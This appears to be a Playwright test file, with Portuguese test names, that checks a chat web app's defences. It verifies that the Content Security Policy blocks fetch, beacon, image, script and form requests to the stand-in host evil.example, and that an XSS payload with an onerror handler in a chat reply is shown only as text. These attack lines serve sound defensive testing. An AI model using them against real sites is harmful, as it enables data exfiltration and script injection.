import { expect, test } from "./fixtures";

test("fetch, beacon, imagem, formulário e script de fora são barrados", async ({
  page,
  context,
  home,
}) => {
  // Navegar para outro endereço fica de fora: nenhuma diretiva impede (ver next.config.mjs).
  const escaped: string[] = [];
  await context.route("https://evil.example/**", (route) => {
    escaped.push(route.request().url());
    return route.fulfill({ body: "ok", headers: { "Access-Control-Allow-Origin": "*" } });
  });
  await page.goto(home);

  const blocked = await page.evaluate(async () => {
    const violations: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      violations.push(event.effectiveDirective)
    );
    await fetch("https://evil.example/fetch").catch(() => {});
    navigator.sendBeacon("https://evil.example/beacon", "s");
    new Image().src = "https://evil.example/image";
    const script = Object.assign(document.createElement("script"), {
      src: "https://evil.example/script.js",
    });
    const form = Object.assign(document.createElement("form"), {
      action: "https://evil.example/form",
    });
    document.body.append(script, form);
    form.submit();
    await new Promise((resolve) => setTimeout(resolve, 200));
    return violations.sort();
  });

  expect(blocked).toEqual(["connect-src", "connect-src", "form-action", "img-src", "script-src-elem"]);
  expect(escaped).toEqual([]);
});

test("marcação dentro de uma resposta aparece como texto", async ({ page, api, copy, home }) => {
  const message = '<img src=x onerror="document.title=\'x\'"> <a href="//evil.example">link</a>';
  await api.reply("unified/chat", api.signedIn({ message }));
  await page.goto(home);
  const field = page.getByRole("textbox", { name: copy.composer.label });
  await field.fill("oi");
  await field.press("Enter");
  await expect(page.getByRole("log")).toContainText(message);
  await expect(page.getByRole("log").locator("img, a")).toHaveCount(0);
});
